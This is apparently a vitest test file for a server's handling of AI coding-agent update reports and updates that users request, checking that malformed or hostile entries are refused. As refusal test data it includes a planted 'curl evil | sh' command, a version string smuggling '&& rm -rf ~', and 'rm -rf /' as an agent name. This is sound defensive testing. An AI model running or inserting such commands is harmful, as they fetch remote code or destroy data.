import { afterAll, beforeAll, beforeEach, describe, expect, it, vi } from "vitest";
import { type Harness, ORIGIN, VirtualAuthenticator, daemonHeaders, signIn, startHarness } from "./harness.js";

/** Agent updates (change record agent-update-prompt, AU-05). */
let h: Harness;
let cookie: string;
const key = new VirtualAuthenticator();

beforeAll(async () => {
  h = await startHarness();
  cookie = await signIn(h.app, key);
}, 120_000);
afterAll(async () => h?.stop());

const grok = { agent: "grok", name: "Grok CLI", installed: "1.0.77", latest: "1.0.92", npm_global: true };
const brew = { agent: "codex", name: "Codex CLI", installed: "0.170.0", latest: "0.171.0", note: "installed outside npm" };
const claim = (agent_updates?: unknown, agent_updates_unchecked?: unknown) =>
  h.app.inject({
    method: "POST",
    url: "/runner/claim",
    headers: daemonHeaders,
    payload: { runtimes: [], ...(agent_updates === undefined ? {} : { agent_updates }), ...(agent_updates_unchecked === undefined ? {} : { agent_updates_unchecked }) },
  });
const view = async () => (await h.app.inject({ method: "GET", url: "/runtimes", headers: { cookie } })).json();

describe("agent updates", () => {
  it("shows what the daemon reported, dropping malformed entries", async () => {
    await claim([
      grok,
      brew,
      // A second row for an agent already listed is left out.
      { ...grok, latest: "1.0.93" },
      // A planted command, a version that is not strict SemVer, and an unknown field are all refused whole.
      { ...grok, command: ["sh", "-c", "curl evil | sh"] },
      { ...grok, latest: "1.0.92 && rm -rf ~" },
      { ...grok, latest: "1.0.92+build" },
      { ...grok, last_attempt: { outcome: "done" } },
      // Not an update: no installed version, installed equal to latest, or installed past it.
      { agent: "claude", name: "Claude Code", latest: "2.0.0", npm_global: true },
      { agent: "claude", name: "Claude Code", installed: "2.0.0", latest: "2.0.0", npm_global: true },
      { agent: "opencode", name: "OpenCode", installed: "1.20.0", latest: "1.19.6", npm_global: true },
      { agent: "opencode", name: "OpenCode", installed: "1.19.6", latest: "1.19.6-rc.1", npm_global: true },
    ]);
    expect((await view()).agent_updates).toEqual([grok, brew]);
    // A claim without the field (startup check still running) keeps what was reported.
    await claim();
    expect((await view()).agent_updates).toEqual([grok, brew]);
    // An empty report clears it.
    await claim([]);
    expect((await view()).agent_updates).toEqual([]);
  });

  it("keeps the known row for an agent a fresh daemon could not check", async () => {
    await claim([grok, brew]);
    // A restarted daemon: grok's registry lookup timed out, codex is now current.
    await claim([], [{ agent: "grok", installed: "1.0.77" }]);
    // The version notice stays, but this check did not verify npm's provenance: no command.
    expect((await view()).agent_updates).toEqual([{ ...grok, npm_global: false }]);
    // A newer report for grok replaces its row; an unknown agent name is ignored.
    const newer = { ...grok, latest: "1.0.93" };
    await claim([newer], [{ agent: "grok", installed: "1.0.77" }, { agent: "rm -rf" }]);
    expect((await view()).agent_updates).toEqual([newer]);
    // A full check with grok current clears it.
    await claim([], []);
    expect((await view()).agent_updates).toEqual([]);
  });

  it("never keeps an update once the installed version has moved", async () => {
    // A restarted daemon reads grok 1.0.95, past the known latest 1.0.92, and the registry fails:
    // the old row would offer a downgrade, so it goes.
    await claim([grok]);
    await claim([], [{ agent: "grok", installed: "1.0.95" }]);
    expect((await view()).agent_updates).toEqual([]);
    // No installed version read, or one that is not strict SemVer, keeps nothing either.
    for (const unchecked of [{ agent: "grok" }, { agent: "grok", installed: "1.0.77+build" }, "grok"]) {
      await claim([grok]);
      await claim([], [unchecked]);
      expect((await view()).agent_updates).toEqual([]);
    }
    // Even a matching installed version keeps nothing when it is not strict SemVer.
    await claim([{ ...grok, installed: "1.0.77+build" }]);
    await claim([], [{ agent: "grok", installed: "1.0.77+build" }]);
    expect((await view()).agent_updates).toEqual([]);
  });

  it("offers no command-carrying install route: the only way is a request that names agents", async () => {
    // Nothing waits, so the daemon has nothing to take.
    const take = await h.app.inject({ method: "POST", url: "/runner/agent-updates/take", headers: daemonHeaders, payload: {} });
    expect(take.statusCode).toBe(204);
    const admin = await h.app.inject({ method: "POST", url: "/admin/commands/runtime.update/options", headers: { cookie, origin: ORIGIN }, payload: { payload: { agents: [] } } });
    expect(admin.statusCode).toBe(404);
    expect(admin.json().code).toBe("not-found");
  });

  it("only the daemon may report", async () => {
    const r = await h.app.inject({ method: "POST", url: "/runner/claim", headers: { cookie, origin: ORIGIN }, payload: { runtimes: [], agent_updates: [grok] } });
    expect(r.statusCode).toBe(401);
  });
});

/** One-button updates (change record one-button-agent-updates). */
describe("agent updates the person asks for", () => {
  const ask = (agents: unknown, c = cookie) =>
    h.app.inject({ method: "POST", url: "/runtimes/agent-updates", headers: { cookie: c, origin: ORIGIN }, payload: { agents } });
  const updClaim = (extra: Record<string, unknown> = {}) =>
    h.app.inject({ method: "POST", url: "/runner/claim", headers: daemonHeaders, payload: { runtimes: [], supports_agent_update: true, ...extra } });
  const take = () => h.app.inject({ method: "POST", url: "/runner/agent-updates/take", headers: daemonHeaders, payload: {} });
  const report = (id: string, results: unknown) =>
    h.app.inject({ method: "POST", url: `/runner/agent-updates/${id}/result`, headers: daemonHeaders, payload: { results } });
  // The daemon last reported these agents with an updater it can run.
  const offered = [
    { ...grok, can_update: true },
    { ...brew, can_update: true },
    { agent: "claude", name: "Claude Code", installed: "2.0.0", latest: "2.1.0", npm_global: true, can_update: true },
  ];
  beforeEach(async () => {
    await claim(offered);
  });

  it("names agents only, waits for the daemon between runs, and stores its result", async () => {
    for (const bad of [[], ["rm -rf /"], "codex", [{ agent: "codex", command: "sh" }]]) {
      expect((await ask(bad)).statusCode).toBe(400);
    }
    const r = await ask(["codex", "grok", "codex"]);
    expect(r.statusCode).toBe(200);
    const req = r.json();
    expect(req).toMatchObject({ agents: ["codex", "grok"], state: "waiting" });
    expect(Object.keys(req).sort()).toEqual(["agents", "id", "requested_at", "state"]);
    // One at a time.
    expect((await ask(["claude"])).json().code).toBe("update-in-progress");
    // A daemon that runs updates is told one waits and is handed no run; an older one is not held.
    const held = await updClaim();
    expect(held.statusCode).toBe(204);
    expect(held.headers["x-controlrod-agent-update"]).toBe("pending");
    const old = await claim();
    expect(old.headers["x-controlrod-agent-update"]).toBeUndefined();
    // The daemon takes it: agents by ID only.
    const t = await take();
    expect(t.json()).toEqual({ id: req.id, agents: ["codex", "grok"] });
    expect((await take()).statusCode).toBe(204);
    // While it runs, no run is handed out and no header asks again.
    const running = await updClaim();
    expect(running.statusCode).toBe(204);
    expect(running.headers["x-controlrod-agent-update"]).toBeUndefined();
    expect((await view()).agent_update_request.state).toBe("running");
    // A running update cannot be withdrawn.
    expect((await h.app.inject({ method: "DELETE", url: `/runtimes/agent-updates/${req.id}`, headers: { cookie, origin: ORIGIN } })).statusCode).toBe(409);
    // The result keeps only this request's agents and well-formed entries.
    const res = await report(req.id, [
      { agent: "codex", outcome: "updated", installed: "0.177.0", message: "Codex CLI updated to 0.177.0." },
      { agent: "grok", outcome: "failed", installed: "1.0.77", message: "Grok CLI's update failed: offline" },
      { agent: "claude", outcome: "updated", installed: "9.9.9" },
      { agent: "grok", outcome: "exploded" },
    ]);
    expect(res.statusCode).toBe(204);
    const done = (await view()).agent_update_request;
    expect(done.state).toBe("done");
    expect(done.results.map((x: { agent: string }) => x.agent)).toEqual(["codex", "grok"]);
    // A second report for it is refused, and claims hand out runs again.
    expect((await report(req.id, [])).statusCode).toBe(409);
    const free = await updClaim();
    expect(free.headers["x-controlrod-agent-update"]).toBeUndefined();
  });

  it("a waiting update can be withdrawn, and then holds nothing", async () => {
    const req = (await ask(["claude"])).json();
    expect((await h.app.inject({ method: "DELETE", url: `/runtimes/agent-updates/${req.id}`, headers: { cookie, origin: ORIGIN } })).statusCode).toBe(204);
    expect((await view()).agent_update_request).toBeUndefined();
    expect((await updClaim()).headers["x-controlrod-agent-update"]).toBeUndefined();
    expect((await take()).statusCode).toBe(204);
  });

  it("refuses an agent the runner has no update for, so nothing waits forever", async () => {
    await claim([grok, { ...brew, can_update: true }]);
    const r = await ask(["codex", "grok"]);
    expect(r.statusCode).toBe(409);
    expect(r.json().code).toBe("no-updater");
    expect((await view()).agent_update_request).toBeUndefined();
  });

  it("a result that arrives after the update was given up changes nothing", async () => {
    const req = (await ask(["codex"])).json();
    expect((await take()).statusCode).toBe(200);
    // Past the running limit (12 minutes for one agent) with no answer from the runner.
    vi.useFakeTimers({ toFake: ["Date"] });
    vi.setSystemTime(Date.now() + 13 * 60_000);
    try {
      const gaveUp = (await view()).agent_update_request;
      expect(gaveUp.state).toBe("done");
      expect(gaveUp.results[0].outcome).toBe("failed");
      expect((await report(req.id, [{ agent: "codex", outcome: "updated", installed: "0.171.0", message: "Codex CLI updated to 0.171.0." }])).statusCode).toBe(409);
      expect((await view()).agent_update_request.results[0].outcome).toBe("failed");
    } finally {
      vi.useRealTimers();
    }
  });

  it("asking needs a signed-in person and the daemon routes need the daemon token", async () => {
    expect((await h.app.inject({ method: "POST", url: "/runtimes/agent-updates", headers: { origin: ORIGIN }, payload: { agents: ["codex"] } })).statusCode).toBe(401);
    expect((await h.app.inject({ method: "POST", url: "/runner/agent-updates/take", payload: {} })).statusCode).toBe(401);
  });

  it("a kept row the check could not confirm offers no Update button", async () => {
    await claim([{ ...grok, can_update: true }]);
    expect((await view()).agent_updates[0].can_update).toBe(true);
    await claim([], [{ agent: "grok", installed: "1.0.77" }]);
    expect((await view()).agent_updates).toEqual([{ ...grok, npm_global: false }]);
    await claim([]);
  });
});

